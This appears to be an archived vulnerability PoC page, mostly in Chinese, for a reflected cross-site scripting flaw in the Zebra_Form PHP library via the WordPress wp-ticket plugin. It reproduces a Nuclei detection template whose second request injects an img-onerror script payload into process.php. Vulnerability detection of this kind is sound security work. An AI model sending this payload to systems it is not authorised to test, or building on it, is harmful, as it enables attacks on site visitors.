---
title: 'wordpress-zebra-form-xss: Zebra_Form PHP Library <= 2.9.8 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-zebra-form-xss.yaml
biupoc_url: https://poc.biu.life/ti/3oqtgdxc_SWdOB5TgX8GWJdD3Urp0_Y2xGmr7dEBp9TV2d-_8oSq6eZijVuY5lEJGSctXNXBOGDD4NveEGkR4yBNP1bNvUjlINkDqD-7OZc6VHORzpIS2i9yHcv7klFlcFs
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/wordpress_zebra_form_xss/
- https://wpscan.com/vulnerability/e4b796fa-3215-43ff-a6aa-71f6e1db25e5/
- https://www.wordfence.com/threat-intel/vulnerabilities/detail/zebra-form-php-library-298-reflected-cross-site-scripting
- https://wpscan.com/blog/vulnerability-in-zebra_form-php-library-affects-multiple-wordpress-plugins/
- https://seguridadwp.es/vulnerabilidades-wp/2021/02/teaser-maker-standard-zebra-form-php-library-2-9-8-reflected-cross-site-scriptin-664c63c3
- https://github.com/stefangabos/Zebra_Form
---

# wordpress-zebra-form-xss: Zebra_Form PHP Library <= 2.9.8 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3oqtgdxc_SWdOB5TgX8GWJdD3Urp0_Y2xGmr7dEBp9TV2d-_8oSq6eZijVuY5lEJGSctXNXBOGDD4NveEGkR4yBNP1bNvUjlINkDqD-7OZc6VHORzpIS2i9yHcv7klFlcFs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zebra_Form PHP library 2.9.8 and prior (which is used by some WordPress plugins) is affected by reflected cross-site scripting vulnerabilities via process.php.

## PoC

```yaml
id: wordpress-zebra-form-xss

info:
  name: Zebra_Form PHP Library <= 2.9.8 - Cross-Site Scripting
  author: madrobot
  severity: medium
  description: |
    Zebra_Form PHP library 2.9.8 and prior (which is used by some WordPress plugins) is affected by reflected cross-site scripting vulnerabilities via process.php.
  reference:
    - https://blog.wpscan.com/2021/02/15/zebra-form-xss-wordpress-vulnerability-affects-multiple-plugins.html
    - https://wpscan.com/vulnerability/e4b796fa-3215-43ff-a6aa-71f6e1db25e5
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: wordpress,xss,wp,wpscan,intrusive,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/wp-ticket/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - 'WP Ticket'
          - 'Tags:'
        condition: and

  - raw:
      - |
        POST /wp-content/plugins/wp-ticket/assets/ext/zebraform/process.php?form=%3C/script%3E%3Cimg%20src%20onerror=alert(document.domain)%3E&control=upload HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
        Content-Type: multipart/form-data; boundary=---------------------------77916619616724262872902741074
        Origin: null

        -----------------------------77916619616724262872902741074
        Content-Disposition: form-data; name="upload"; filename="{{randstr}}.txt"
        Content-Type: text/plain
        Test
        -----------------------------77916619616724262872902741074--

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "</script><img src onerror=alert(document.domain)>"

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502202db18725f640ae381907a94beb780e535ae38c4edb87d685b71cdb97c35630bb022100eea33f7db202c5b3b356f858005cf9b5e497bfed21e5cf3928b2da8458c4f532:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-zebra-form-xss-zebra-form-php-library-2-9-8-cross-site-scripting.yaml`](../../pocs/2025/2025_wordpress-zebra-form-xss-zebra-form-php-library-2-9-8-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-zebra-form-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/wordpress_zebra_form_xss/
- https://wpscan.com/vulnerability/e4b796fa-3215-43ff-a6aa-71f6e1db25e5/
- https://www.wordfence.com/threat-intel/vulnerabilities/detail/zebra-form-php-library-298-reflected-cross-site-scripting
- https://wpscan.com/blog/vulnerability-in-zebra_form-php-library-affects-multiple-wordpress-plugins/
- https://seguridadwp.es/vulnerabilidades-wp/2021/02/teaser-maker-standard-zebra-form-php-library-2-9-8-reflected-cross-site-scriptin-664c63c3
- https://github.com/stefangabos/Zebra_Form
